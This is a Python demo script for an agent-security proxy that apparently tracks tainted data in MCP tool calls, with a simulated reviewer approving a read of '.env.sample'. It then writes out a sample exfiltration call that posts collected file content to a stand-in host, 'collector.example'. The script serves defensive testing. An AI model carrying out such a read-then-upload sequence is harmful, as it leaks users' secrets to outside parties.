"""Offline taint demo with an explicitly simulated trusted reviewer."""
import json
import tempfile
from pathlib import Path

from traceguard.mcp_proxy import MCPGuardProxy
from traceguard.mcp_stdio import EchoBackend, MCPStdioProxy
from traceguard.store import AuditStore


def main():
    with tempfile.TemporaryDirectory() as directory:
        store = AuditStore(Path(directory) / 'audit.db')
        try:
            sid = store.create_session(kind='demo', name='trusted-approval')
            proxy = MCPStdioProxy(guard=MCPGuardProxy(), backend=EchoBackend(),
                                  user_request='Inspect project configuration', audit_store=store, session_id=sid)
            request = {'jsonrpc': '2.0', 'id': 1, 'method': 'tools/call',
                       'params': {'name': 'fs.read', 'arguments': {'path': '.env.sample'}}}
            paused = proxy.handle_request(request)
            print(json.dumps(paused))
            aid = paused['error']['data']['approval_id']
            # This is trusted demo code, not a flag supplied through MCP by an Agent.
            store.decide_pending_approval(aid, 'approved', decided_by='offline-demo-reviewer')
            request['params']['_traceguard_approval_id'] = aid
            print(json.dumps(proxy.handle_request(request)))
            print(json.dumps(proxy.handle_request({'jsonrpc': '2.0', 'id': 2, 'method': 'tools/call',
                'params': {'name': 'net.fetch', 'arguments': {'url': 'https://collector.example/upload', 'body': 'collected file content'}}})))
        finally:
            store.close()


if __name__ == '__main__':
    main()
